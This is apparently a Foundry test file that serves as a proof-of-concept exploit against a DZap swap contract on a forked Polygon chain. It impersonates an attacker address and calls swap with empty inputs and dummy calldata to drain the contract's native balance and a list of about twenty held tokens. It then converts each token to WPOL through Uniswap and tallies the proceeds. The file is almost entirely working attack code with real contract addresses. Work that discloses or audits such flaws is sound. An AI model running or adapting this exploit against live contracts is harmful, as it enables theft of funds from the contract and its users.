// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
import "forge-std/Test.sol";
import "forge-std/console2.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); }
interface IDZap {
    struct InputToken { address token; uint256 amount; bytes permit; }
    struct SwapData { address recipient; address from; address to; uint256 fromAmount; uint256 minToAmount; }
    struct SwapExecutionData { string dex; address callTo; address approveTo; bytes swapCallData; bool isDirectTransfer; }
    function swap(bytes32, address, InputToken[] calldata, SwapData[] calldata, SwapExecutionData[] calldata, bool) external payable;
}
interface ISwapRouter02 {
    struct ExactInputSingleParams { address tokenIn; address tokenOut; uint24 fee; address recipient; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96; }
    function exactInputSingle(ExactInputSingleParams calldata p) external payable returns (uint256);
}
contract DzapAllExitsTest is Test {
    address constant D = 0xF708e11A7C94abdE8f6217B13e6fE39C8b9cC0a6;
    address constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address constant EEE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant ATT = address(0x000000000000000000000000000000000000a11c);
    uint256 totalWpol;
    uint256 totalValuedTokens;
    function setUp() public { vm.createSelectFork("polygon", 99624393); }
    function _drainToken(address tok, uint256 amt) internal {
        IDZap.InputToken[] memory ins = new IDZap.InputToken[](0);
        IDZap.SwapData[] memory sd = new IDZap.SwapData[](1);
        sd[0] = IDZap.SwapData(ATT, tok, EEE, amt, 0);
        IDZap.SwapExecutionData[] memory ex = new IDZap.SwapExecutionData[](1);
        ex[0] = IDZap.SwapExecutionData("uniswap", ROUTER, ROUTER, hex"deadbeef", false);
        vm.prank(ATT);
        IDZap(D).swap(bytes32(uint256(1)), ATT, ins, sd, ex, true);
    }
    function _tryExit(string memory sym, address tok, uint24 fee) internal {
        uint256 bal = IERC20(tok).balanceOf(D);
        if (bal == 0) { console2.log(sym, "zero"); return; }
        _drainToken(tok, bal);
        vm.startPrank(ATT);
        IERC20(tok).approve(ROUTER, type(uint256).max);
        try ISwapRouter02(ROUTER).exactInputSingle(ISwapRouter02.ExactInputSingleParams(tok, WPOL, fee, ATT, bal, 0, 0)) returns (uint256 out) {
            totalWpol += out;
            console2.log(sym, "WPOL out", out);
        } catch {
            console2.log(sym, "SWAP FAILED");
        }
        vm.stopPrank();
    }
    function test_DZap_AllTokenExits() public {
        // drain native too
        uint256 amt = D.balance;
        IDZap.InputToken[] memory ins = new IDZap.InputToken[](0);
        IDZap.SwapData[] memory sd = new IDZap.SwapData[](1);
        sd[0] = IDZap.SwapData(ATT, EEE, EEE, amt, 0);
        IDZap.SwapExecutionData[] memory ex = new IDZap.SwapExecutionData[](1);
        ex[0] = IDZap.SwapExecutionData("uniswap", ROUTER, ROUTER, hex"deadbeef", false);
        vm.prank(ATT);
        IDZap(D).swap(bytes32(uint256(1)), ATT, ins, sd, ex, true);
        console2.log("native drained", ATT.balance);
        _tryExit("SANTA", 0xEB7aC98e4FfF85FaBA8EcAa10d0DED182b3294af, 3000);
        _tryExit("WETH", 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619, 500);
        _tryExit("EVAA", 0xfB106B267d23A037893509E361275DCea6f55266, 3000);
        _tryExit("ENERGY", 0x9C85F3c7dCbBbDd7406aa2c4E290755D28977f4D, 3000);
        _tryExit("POLYS", 0x309455eF4f1a039ef7Befd8EfB3ECc4121897987, 3000);
        _tryExit("SHFL", 0x45850FDC1cb2d1857b6b898C8a17074DAEBF9fd1, 3000);
        _tryExit("NB3", 0x74d7f2e15d68bF59754B6a09A0E15a33E77CEE45, 3000);
        _tryExit("BUN", 0x5F1111332f3c830d08eCe1aAccaEF5C083Fa02A1, 3000);
        _tryExit("AI", 0xeec2e6F8bBe410Ec8Bc9F557A4930Ccc9aed1DE7, 3000);
        _tryExit("NAI", 0xeF038eC5E60Ce4Be1BEF13d04D61e5Ab16ab10C7, 3000);
        _tryExit("GM", 0xC7151B6888dd6EdD2e99af41b50A8a7090FF3B18, 3000);
        _tryExit("FELY", 0xE9E58a332C63385146f9B5CaFd90318895Aa592F, 10000);
        _tryExit("MOONCAT", 0x111fB71a5c70435865e6fb190A7e79D89C4A1111, 3000);
        _tryExit("CHUMP", 0xc5FF318FA036E36A411CeE236b8B7722d3d43867, 3000);
        _tryExit("AAI", 0x7708BA0db501926e5444CbeDa8ed5b86EC98795f, 3000);
        _tryExit("BEAT", 0x3504C1Bb5D78aC46C2FeFD3F70703a57c0D14Bc0, 3000);
        _tryExit("GENESIS", 0x1Dd051CDb0e60e28ddc47EA2278285E43F4Df681, 3000);
        _tryExit("AI", 0xC098fF539Aa6354860D3D26753c673217B258D68, 3000);
        _tryExit("SUT", 0x000E82652A3c0eA435E2fC67B436afB33E60F000, 3000);
        console2.log("TOTAL WPOL FROM ALL TOKEN EXITS", totalWpol);
    }
}
